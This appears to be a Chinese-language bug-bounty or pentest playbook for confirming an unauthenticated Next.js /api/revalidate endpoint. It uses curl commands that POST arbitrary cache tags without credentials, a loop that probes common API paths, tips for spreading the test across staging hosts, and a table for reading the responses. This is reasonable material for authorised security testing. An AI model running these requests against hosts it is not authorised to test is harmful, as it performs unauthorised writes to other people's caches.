# Next.js /api/revalidate 零鉴权：任意 cache tag 被服务端消费

## 适用 / 前置
- 目标为 Next.js（App Router）。`/api/revalidate` 通常是自建 route handler
  （`app/api/revalidate/route.ts`），官方示例形态要求校验 `?secret=<REVALIDATE_TOKEN>`
  或 `Authorization`；运维为了"内网定时刷新"把校验删掉/注释掉，就会变成零鉴权写操作。
- 公网可达，**不需要任何 Cookie / Authorization / Bearer / secret**。
- curl 必须 `--noproxy '*'`（本机代理会返回代理错误页或改写请求，污染判据）。
- 一次请求只打一个主机，不要并发刷（缓存失效是真实写操作）。

## 复现四步（缺任何一步都可能误判）

### 步骤 0 —— 先确认 /api 面是真实注册的 handler，不是整站兜底
```bash
H=https://<candidate-host>
# 随机路径：Next.js 的 404 是 text/html 大体积（本例两种变体 87620B / 70083B）
curl -sS --noproxy '*' -o /dev/null -w 'rand:%{http_code} %{size_download} %{content_type}\n' "$H/api/zz-not-exist"

# 已知真实 handler 的方法约束（本例 /api/health：GET 200/15B {"status":"OK"}，POST 405）
curl -sS --noproxy '*' -i "$H/api/health" | head -5
```

### 步骤 1 —— 主判据：零凭据 POST 任意 tag，服务端原样回显并消费
```bash
curl -sS --noproxy '*' -X POST "$H/api/revalidate" \
  -H 'Content-Type: application/json' \
  -d '{"tag":"PROOF-<随机串>"}' -i
```
命中形态：
```
HTTP/1.1 200
{"revalidated":true,"tags":["PROOF-<随机串>"],"now":"2026-11-09T22:15:47.165Z","method":"POST"}
```
`tags` 数组里逐字出现我们提交的字符串 = 该 tag 被服务端接受并真实消费（不是静态占位）。

### 步骤 2 —— GET 走同一条 handler（多数实现不区分方法）
```bash
curl -sS --noproxy '*' "$H/api/revalidate" -i
# HTTP/1.1 200, 90B
# {"revalidated":true,"tags":["NEXT_CACHE"],"now":"...","method":"GET"}
```

### 步骤 3 —— 阴性对照（必做，否则无法排除"整站 /api 全放开"）
```bash
for p in auth login cart checkout order voucher redeem coupon user session preview webhook; do
  curl -sS --noproxy '*' -o /dev/null -w "$p:%{http_code} %{size_download}\n" "$H/api/$p"
done
```
本例 14 条候选里除 `/api/health` 外全部 404（87620B 或 70083B 两种 Next.js 404 变体），
⇒ 证明 `/api/revalidate` 是真实注册的 route handler，其"无鉴权"是**该 handler 自身缺失校验**，
不是整站 /api 放开。

## 多环境横向：跨环境 / 跨构建重复的证据价值
逐个 stage 主机跑步骤 0-3，注意响应形状差异：
- `stage` → `{"revalidated":true,"tags":["NEXT_CACHE"],"now":...,"method":"GET"}`（90B）
- `stage2` → 同上且 POST 可回显任意 tag（91B）
- `stage3` → `{"revalidated":true,"now":...,"method":"GET"}`（68B，**无 tags 字段**）
响应字段不一致 ⇒ 是**不同构建版本**，说明该缺陷跨环境、跨版本重复，不是单次部署疏漏。

## 失败 / 阴性判据速查
| 现象 | 含义 / 下一步 |
|---|---|
| 401/403，或 400 `{"message":"Invalid token"}` | handler 有 secret 校验（官方示例形态），本条不成立 |
| 404 + text/html（Next.js 404 页） | 路径不存在或命名不同：试 `/api/revalidate-tag`、`/api/ise/revalidate`、`/api/cache/revalidate` |
| 200 但返回整站 HTML | 被 CDN/前端 SPA 兜底，核对 Host/端口，或该站是 Pages 而非 App Router |
| 405 且 Allow 不含 GET/POST | 方法受限，按 Allow 换方法再打 |
| 502/504 | 源站不可达或上游超时，稍后重试 |
| 200 但 `revalidated:false` | handler 有校验逻辑但走了分支，看 body 里的 error 字段 |

## 影响边界（不要超卖）
- 已证明：任意 cache tag 被匿名提交并由服务端消费，属对 ISR/数据缓存的**未授权写操作**。
- 未证明：能否真正清除 Cloudflare 等 CDN 的边缘缓存（CDN 缓存由独立 cache-control / purge 通道管理）；
  能否借 tag 使业务页面返回过期/缺失数据。定级通常 low~medium，需再补一条"业务可观测影响"才算升级。